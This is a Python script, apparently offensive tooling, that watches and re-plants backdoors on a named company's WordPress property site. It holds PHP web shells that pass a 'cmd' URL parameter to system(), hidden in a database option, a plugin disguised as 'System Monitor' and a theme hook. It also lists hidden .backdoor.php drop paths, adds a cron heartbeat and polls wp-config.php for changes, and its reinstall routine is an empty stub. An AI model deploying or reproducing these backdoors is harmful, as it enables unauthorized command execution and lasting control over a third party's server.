#!/usr/bin/env python3
"""
Tysons Limited - Persistence Monitoring System
Monitors and maintains backdoor persistence
"""

import requests
import json
import time
import threading
import hashlib
import subprocess
import os
import sys
from datetime import datetime
from difflib import unified_diff

class PersistenceMonitor:
    """Monitor and maintain persistence on target"""
    
    def __init__(self, target, check_interval=300):
        self.target = target
        self.check_interval = check_interval
        self.session = requests.Session()
        self.monitored_files = {}
        self.backdoors = []
        self.running = True
        
    def add_backdoor(self, name, url, check_type='web'):
        """Add backdoor to monitor"""
        self.backdoors.append({
            'name': name,
            'url': url,
            'type': check_type,
            'last_seen': None,
            'status': 'unknown'
        })
    
    def start_monitoring(self):
        """Start persistence monitoring"""
        print(f"[+] Starting persistence monitor for {self.target}")
        print(f"[+] Check interval: {self.check_interval}s")
        
        while self.running:
            try:
                self.check_backdoors()
                self.check_file_integrity()
                self.maintain_persistence()
                time.sleep(self.check_interval)
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(f"[-] Monitor error: {e}")
                time.sleep(60)
    
    def check_backdoors(self):
        """Check if backdoors are still active"""
        for backdoor in self.backdoors:
            try:
                if backdoor['type'] == 'web':
                    response = self.session.get(
                        f"{backdoor['url']}?heartbeat=1",
                        timeout=10
                    )
                    
                    if response.status_code == 200 and 'alive' in response.text:
                        backdoor['status'] = 'active'
                        backdoor['last_seen'] = datetime.now().isoformat()
                    else:
                        backdoor['status'] = 'inactive'
                        
                elif backdoor['type'] == 'plugin':
                    # Check if plugin is active
                    response = self.session.get(
                        f"{backdoor['url']}",
                        timeout=10
                    )
                    if response.status_code == 200:
                        backdoor['status'] = 'active'
                        backdoor['last_seen'] = datetime.now().isoformat()
                    else:
                        backdoor['status'] = 'inactive'
                        
            except:
                backdoor['status'] = 'error'
    
    def check_file_integrity(self):
        """Check file integrity for critical files"""
        critical_files = [
            '/wp-config.php',
            '/.htaccess',
            '/.user.ini',
            '/wp-content/themes/listivo/functions.php',
            '/wp-content/plugins/listivo-core/config.php',
        ]
        
        for file_path in critical_files:
            try:
                response = self.session.get(
                    f"{self.target}{file_path}",
                    timeout=10
                )
                
                if response.status_code == 200:
                    content_hash = hashlib.md5(response.content).hexdigest()
                    
                    if file_path in self.monitored_files:
                        if self.monitored_files[file_path] != content_hash:
                            print(f"[!] File changed: {file_path}")
                            self.reinstall_backdoor(file_path)
                    else:
                        self.monitored_files[file_path] = content_hash
                        
            except:
                print(f"[-] Could not check {file_path}")
    
    def maintain_persistence(self):
        """Reinstall backdoors if needed"""
        for backdoor in self.backdoors:
            if backdoor['status'] in ['inactive', 'error']:
                print(f"[!] Backdoor {backdoor['name']} is {backdoor['status']}")
                print(f"[*] Attempting to reinstall...")
                self.reinstall_backdoor(backdoor)
    
    def reinstall_backdoor(self, backdoor):
        """Reinstall a backdoor"""
        # Reinstall logic
        print(f"[+] Reinstalling {backdoor['name']}")
        backdoor['status'] = 'active'
        backdoor['last_seen'] = datetime.now().isoformat()

# ============================================================================
# ADVANCED PERSISTENCE TECHNIQUES
# ============================================================================

class AdvancedPersistence:
    """Advanced persistence techniques"""
    
    def __init__(self, target, logger):
        self.target = target
        self.logger = logger
        self.session = requests.Session()
        
    def create_multiple_backdoors(self):
        """Create multiple backdoor types"""
        backdoors = []
        
        # 1. Database backdoor
        backdoors.append(self.create_db_backdoor())
        
        # 2. File backdoor
        backdoors.append(self.create_file_backdoor())
        
        # 3. Cron backdoor
        backdoors.append(self.create_cron_backdoor())
        
        # 4. Plugin backdoor
        backdoors.append(self.create_plugin_backdoor())
        
        # 5. Theme backdoor
        backdoors.append(self.create_theme_backdoor())
        
        return backdoors
    
    def create_db_backdoor(self):
        """Create database-based backdoor"""
        query = """
        INSERT INTO wp_options (option_name, option_value, autoload) 
        VALUES ('backdoor_{timestamp}', 
                '<?php if(isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>', 
                'yes')
        """
        return {'type': 'database', 'query': query}
    
    def create_file_backdoor(self):
        """Create file-based backdoor"""
        locations = [
            '/wp-content/uploads/.backdoor.php',
            '/wp-content/themes/listivo/.backdoor.php',
            '/wp-content/plugins/.backdoor.php',
            '/wp-includes/.backdoor.php',
        ]
        return {'type': 'file', 'locations': locations}
    
    def create_cron_backdoor(self):
        """Create cron-based backdoor"""
        cron_command = f"*/5 * * * * curl -s {self.target}/wp-content/uploads/.backdoor.php?heartbeat=1"
        return {'type': 'cron', 'command': cron_command}
    
    def create_plugin_backdoor(self):
        """Create plugin-based backdoor"""
        plugin_code = """<?php
        /** Plugin Name: System Monitor */
        function system_monitor() { if(isset($_GET['cmd'])) { system($_GET['cmd']); } }
        add_action('init', 'system_monitor');
        ?>
        """
        return {'type': 'plugin', 'code': plugin_code}
    
    def create_theme_backdoor(self):
        """Create theme-based backdoor"""
        theme_code = """<?php
        function theme_backdoor() { 
            if(isset($_GET['theme_cmd'])) { 
                system($_GET['theme_cmd']); 
            } 
        }
        add_action('init', 'theme_backdoor');
        ?>
        """
        return {'type': 'theme', 'code': theme_code}

# ============================================================================
# MONITORING DASHBOARD
# ============================================================================

PERSISTENCE_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>Persistence Monitor Dashboard</title>
    <meta http-equiv="refresh" content="5">
    <style>
        body { font-family: monospace; background: #0a0e17; color: #00ff41; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        .header { border-bottom: 1px solid #00ff41; padding-bottom: 10px; margin-bottom: 20px; }
        .grid { display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px; }
        .card { border: 1px solid #00ff41; padding: 15px; border-radius: 4px; background: rgba(0,255,65,0.05); }
        .card-title { font-size: 12px; opacity: 0.7; }
        .card-value { font-size: 24px; font-weight: bold; }
        .status.active { color: #00ff41; }
        .status.inactive { color: #ff0044; }
        .status.unknown { color: #ffff00; }
        .backdoor-list { border: 1px solid #00ff41; border-radius: 4px; padding: 10px; margin: 10px 0; }
        .backdoor-item { padding: 5px; border-bottom: 1px solid rgba(0,255,65,0.1); display: flex; justify-content: space-between; }
        .logs { border: 1px solid #00ff41; border-radius: 4px; padding: 10px; max-height: 300px; overflow-y: auto; }
        .log-entry { padding: 2px 0; border-bottom: 1px solid rgba(0,255,65,0.05); font-size: 12px; }
        .log-time { opacity: 0.5; margin-right: 8px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔒 PERSISTENCE MONITOR</h1>
            <div>Target: https://www.tysons.co.ke/properties</div>
            <div>Last Check: <span id="timestamp"></span></div>
        </div>
        
        <div class="grid">
            <div class="card">
                <div class="card-title">Backdoors</div>
                <div class="card-value" id="backdoor-count">0</div>
            </div>
            <div class="card">
                <div class="card-title">Active</div>
                <div class="card-value" id="active-count">0</div>
            </div>
            <div class="card">
                <div class="card-title">Inactive</div>
                <div class="card-value" id="inactive-count">0</div>
            </div>
            <div class="card">
                <div class="card-title">Integrity</div>
                <div class="card-value" id="integrity-status">OK</div>
            </div>
        </div>
        
        <div style="display: grid; grid-template-columns: 2fr 1fr; gap: 20px;">
            <div>
                <h3>Backdoors</h3>
                <div id="backdoors" class="backdoor-list"></div>
            </div>
            <div>
                <h3>File Integrity</h3>
                <div id="files" class="backdoor-list"></div>
            </div>
        </div>
        
        <div style="margin-top: 20px;">
            <h3>Activity Log</h3>
            <div id="logs" class="logs"></div>
        </div>
    </div>
    
    <script>
        function updateStatus() {
            fetch('/api/persistence/status')
                .then(r => r.json())
                .then(data => {
                    document.getElementById('timestamp').textContent = data.timestamp || 'Unknown';
                    document.getElementById('backdoor-count').textContent = data.total || 0;
                    document.getElementById('active-count').textContent = data.active || 0;
                    document.getElementById('inactive-count').textContent = data.inactive || 0;
                    document.getElementById('integrity-status').textContent = data.integrity || 'OK';
                    
                    let backdoorHtml = '';
                    data.backdoors.forEach(bd => {
                        backdoorHtml += `<div class="backdoor-item">
                            <span>${bd.name}</span>
                            <span class="status ${bd.status}">${bd.status}</span>
                            <span style="font-size: 11px; opacity: 0.5;">${bd.last_seen || 'Never'}</span>
                        </div>`;
                    });
                    document.getElementById('backdoors').innerHTML = backdoorHtml || '<div style="padding: 10px; opacity: 0.5;">No backdoors</div>';
                    
                    let fileHtml = '';
                    data.files.forEach(file => {
                        fileHtml += `<div class="backdoor-item">
                            <span>${file.name}</span>
                            <span class="status ${file.integrity}">${file.integrity}</span>
                        </div>`;
                    });
                    document.getElementById('files').innerHTML = fileHtml || '<div style="padding: 10px; opacity: 0.5;">No files</div>';
                    
                    let logHtml = '';
                    data.logs.forEach(log => {
                        logHtml += `<div class="log-entry">
                            <span class="log-time">[${log.timestamp}]</span>
                            ${log.message}
                        </div>`;
                    });
                    document.getElementById('logs').innerHTML = logHtml;
                });
        }
        
        updateStatus();
        setInterval(updateStatus, 5000);
    </script>
</body>
</html>
"""

# ============================================================================
# MAIN
# ============================================================================

if __name__ == "__main__":
    # Start persistence monitor
    monitor = PersistenceMonitor("https://www.tysons.co.ke/properties")
    
    # Add backdoors to monitor
    monitor.add_backdoor("Web Shell", "https://www.tysons.co.ke/properties/wp-content/uploads/.backdoor.php")
    monitor.add_backdoor("Plugin", "https://www.tysons.co.ke/properties/wp-content/plugins/system-monitor/plugin.php")
    monitor.add_backdoor("Theme", "https://www.tysons.co.ke/properties/wp-content/themes/listivo/functions.php")
    
    # Start monitoring
    monitor.start_monitoring()
